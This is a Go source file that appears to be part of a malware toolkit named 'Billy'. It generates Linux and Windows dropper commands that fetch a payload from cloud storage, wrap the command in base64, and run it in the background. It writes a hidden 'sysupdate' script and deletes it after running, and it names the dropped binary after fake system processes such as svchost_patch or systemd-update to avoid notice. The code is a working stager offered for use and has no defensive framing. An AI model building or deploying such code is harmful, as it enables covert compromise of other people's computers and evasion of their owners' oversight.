package scripts

import (
	"Billy/domain/constants"
	"Billy/domain/storage"
	"crypto/rand"
	"fmt"
	"math/big"
	"path"
	"strings"
)

var installation_script_linux = `echo "%s && chmod +x %s && %s"  > /tmp/.sysupdate.sh ; chmod +x /tmp/.sysupdate.sh ; /tmp/.sysupdate.sh & disown ; rm /tmp/.sysupdate.sh`
var installation_script_windows = `Set-Content -Path "$env:TEMP\\sysupdate.bat" -Value 'powershell -Command "%s; Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = ''%s'' }; exit"'; cmd /c $env:TEMP\\sysupdate.bat`

func GetInstallationScript(storage storage.CloudStorage, link, platform string) string {
	file := getMasqueradedName(platform)

	installation_script := installation_script_linux
	if platform == "windows" {
		installation_script = installation_script_windows
	}

	cloud_installer_script := validateQuotes(wrapWithBase64(storage.GetDownloadScript(link, platform, file), platform))

	script := fmt.Sprintf(installation_script, cloud_installer_script, file, file)
	if platform == "windows" {
		script = fmt.Sprintf(installation_script, cloud_installer_script, file)
	}

	return runInBackgroungWithExit(wrapWithBase64(script, platform), platform)
}

func getMasqueradedName(platform string) string {
	windowsNames := []string{"svchost_patch_%d.exe", "winupdate_helper_%d.exe", "msedge_crit_%d.exe", "onedrive_fix_%d.exe", "nv_container_s_%d.exe"}
	linuxNames := []string{"/tmp/systemd-update_%d", "/tmp/network-daemon_%d", "/tmp/cron-helper_%d", "/tmp/syslog-service_%d"}

	var name string
	if platform == "windows" {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(windowsNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = path.Join(constants.TempDir, windowsNames[n.Int64()])
	} else {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(linuxNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = linuxNames[n.Int64()]
	}

	randNum, err := rand.Int(rand.Reader, big.NewInt(1000))
	if err != nil {
		randNum = big.NewInt(0)
	}
	return fmt.Sprintf(name, randNum)
}

func validateQuotes(script string) string {
	return strings.ReplaceAll(script, "\"", "\\\"")
}
